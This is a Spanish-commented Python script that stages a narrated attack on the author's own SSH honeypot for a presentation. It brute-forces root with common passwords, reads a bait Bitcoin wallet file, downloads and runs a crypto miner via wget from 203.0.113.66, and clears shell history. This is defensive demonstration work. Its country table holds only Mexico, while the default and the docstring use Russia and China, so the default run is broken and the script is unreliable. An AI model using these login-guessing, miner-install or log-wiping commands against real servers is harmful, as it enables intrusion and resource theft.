"""Ataque de DEMOSTRACIÓN contra tu propio flytrap, narrado paso a paso para la presentación.

Proyecta la terminal y el dashboard lado a lado: aquí se ve lo que "hace el atacante" y allá
aparece en vivo (línea en el mapa desde el país que elijas, feed, sonido, cebo, replay).

Es un ataque SIMULADO contra tu propia trampa: no se descarga nada real ni se toca otro equipo.
La sesión queda marcada como "demo" en el dashboard y NO entra a la lista negra.

Uso (PowerShell, desde la carpeta del proyecto):
    python scripts/ataque_demo.py                 # desde Rusia, ritmo de presentación
    python scripts/ataque_demo.py --pais CN       # desde China
    python scripts/ataque_demo.py --rapido        # sin pausas largas (para ensayar)
El token de demo se lee de scripts/.demo_token (o de --token).
"""
from __future__ import annotations

import argparse
import asyncio
import os
import random
import sys
from pathlib import Path

import asyncssh

PAISES = {  # código: (nombre, IP de ejemplo, lat, lon)
    "MX": ("México", "201.150.22.9", 19.43, -99.13),
}

# ---------------------------------------------------------------- narración en colores
C = {"t": "\x1b[1;95m", "n": "\x1b[96m", "ok": "\x1b[92m", "bad": "\x1b[91m", "dim": "\x1b[90m", "y": "\x1b[93m", "x": "\x1b[0m"}


def narrar(texto: str, color: str = "n") -> None:
    print(f"\n{C[color]}{texto}{C['x']}", flush=True)


def titulo(texto: str) -> None:
    print(f"\n{C['t']}{'━' * 70}\n  {texto}\n{'━' * 70}{C['x']}", flush=True)


class Demo:
    def __init__(self, args: argparse.Namespace) -> None:
        self.a = args
        nombre, ip, lat, lon = PAISES[args.pais]
        self.pais = nombre
        self.version = f"OpenSSH_9.6p1 demo/{args.token}/{ip}/{args.pais}/{lat}/{lon}"
        self.ip = ip

    async def pausa(self, s: float) -> None:
        await asyncio.sleep(s * (0.25 if self.a.rapido else 1))

    async def intento(self, usuario: str, clave: str) -> asyncssh.SSHClientConnection | None:
        print(f"{C['dim']}  $ ssh {usuario}@{self.a.host}   (contraseña: {clave}){C['x']}", flush=True)
        try:
            conn = await asyncssh.connect(
                self.a.host, self.a.port, username=usuario, password=clave, known_hosts=None,
                client_version=self.version, preferred_auth="password", connect_timeout=15)
            print(f"{C['ok']}  ✔ ¡Entró! El servidor aceptó '{clave}'.{C['x']}", flush=True)
            return conn
        except asyncssh.PermissionDenied:
            print(f"{C['bad']}  ✘ Permission denied (contraseña incorrecta){C['x']}", flush=True)
            return None

    async def teclear(self, proc: asyncssh.SSHClientProcess, cmd: str, espera: float = 1.4) -> None:
        for ch in cmd:                                   # tecleo "humano" (así se verá en el replay)
            proc.stdin.write(ch)
            await asyncio.sleep(random.uniform(0.04, 0.11) * (0.3 if self.a.rapido else 1))
        proc.stdin.write("\n")
        await self.pausa(espera)

    async def correr(self) -> None:
        titulo(f"ATAQUE DE DEMOSTRACIÓN · origen simulado: {self.pais} ({self.ip})")
        narrar("Esto es lo que hace un atacante real. Miren el dashboard: todo va a aparecer en vivo.", "y")
        await self.pausa(3)

        titulo("FASE 1 · Reconocimiento: buscar servidores con SSH abierto")
        narrar(f"Los bots escanean internet buscando el puerto 22. Encuentran {self.a.host}…")
        await self.pausa(3)

        titulo("FASE 2 · Fuerza bruta: probar contraseñas comunes")
        narrar("Prueban contraseñas de una lista (en el mapa aparece la línea ámbar).")
        conn = None
        for clave in ("Verano2024!", "admin2023", "123456"):
            conn = await self.intento("root", clave)
            if conn:
                break
            await self.pausa(1.5)
        if conn is None:
            narrar("No pudo entrar (¿el honeypot está apagado o el token no coincide?).", "bad")
            return
        await self.pausa(2)

        titulo("FASE 3 · Ya adentro: el atacante cree que es un servidor real")
        proc = await conn.create_process(term_type="xterm-256color", term_size=(110, 32))

        async def mostrar() -> None:                    # lo que responde el servidor, en vivo
            try:
                while True:
                    data = await proc.stdout.read(4096)
                    if not data:
                        return
                    sys.stdout.write(data)
                    sys.stdout.flush()
            except Exception:  # noqa: BLE001
                return

        lector = asyncio.create_task(mostrar())
        await self.pausa(3)

        narrar("① ¿Quién soy y qué máquina es?", "y")
        await self.teclear(proc, "whoami")
        await self.teclear(proc, "uname -a")
        await self.teclear(proc, "cat /proc/cpuinfo | grep 'model name' | head -1")

        narrar("② Explorar: ¿qué hay de valor aquí?", "y")
        await self.teclear(proc, "ls -la")
        await self.teclear(proc, "cat notes.txt", 2.5)
        narrar("   👀 La nota menciona una cartera de Bitcoin en /root/.secret…", "y")
        await self.pausa(2)

        narrar("③ Ir por la cartera (es un CEBO: todo es falso)", "y")
        await self.teclear(proc, "ls -la ~/.secret")
        await self.teclear(proc, "cat ~/.secret/btc_wallet_backup.txt", 3)
        narrar("   🪤 ¡Cayó en el cebo! En el feed aparece en dorado. La frase semilla es inventada.", "ok")
        await self.pausa(2)

        narrar("④ Instalar un minero de criptomonedas (la descarga NUNCA ocurre de verdad)", "y")
        await self.teclear(proc, "cd /tmp && wget http://203.0.113.66/xmrig -O .kworker", 2.5)
        await self.teclear(proc, "chmod +x .kworker && ./.kworker -o stratum+tcp://pool.example:3333", 2)
        narrar("   El 'malware' no corre: en la trampa todo es simulado.", "ok")

        narrar("⑤ Borrar huellas y salir", "y")
        await self.teclear(proc, "history -c")
        await self.teclear(proc, "exit", 2)
        lector.cancel()
        conn.close()

        titulo("FIN · ¿Qué vio flytrap?")
        narrar("• Mapa: línea desde " + self.pais + " hasta el servidor (morada: intentó instalar malware).")
        narrar("• Feed: contraseñas probadas, comandos, la descarga y el 🪤 cebo.")
        narrar("• Sesiones → filtro Crítico / ✨ Interesantes: resumen y replay de todo lo que tecleó.")
        narrar("• Etiquetada como 'demo': no cuenta para la lista negra.", "dim")


def leer_token(cli: str | None) -> str:
    if cli:
        return cli
    if os.environ.get("FLYTRAP_DEMO_TOKEN"):
        return os.environ["FLYTRAP_DEMO_TOKEN"]
    f = Path(__file__).with_name(".demo_token")
    if f.exists():
        return f.read_text(encoding="utf-8").strip()
    sys.exit("Falta el token de demo: ponlo en scripts/.demo_token o usa --token")


def main() -> None:
    if os.name == "nt":
        os.system("")                                  # activa colores ANSI en la consola de Windows
    for stream in (sys.stdout, sys.stderr):
        if hasattr(stream, "reconfigure"):
            stream.reconfigure(encoding="utf-8", errors="replace")
    p = argparse.ArgumentParser(description="Ataque de demostración narrado contra tu flytrap")
    p.add_argument("--host", default="52.237.165.124")
    p.add_argument("--port", type=int, default=22)
    p.add_argument("--pais", default="RU", choices=sorted(PAISES))
    p.add_argument("--token", default=None)
    p.add_argument("--rapido", action="store_true", help="pausas cortas (para ensayar)")
    args = p.parse_args()
    args.token = leer_token(args.token)
    try:
        asyncio.run(Demo(args).correr())
    except KeyboardInterrupt:
        print("\nDemo interrumpida.")


if __name__ == "__main__":
    main()
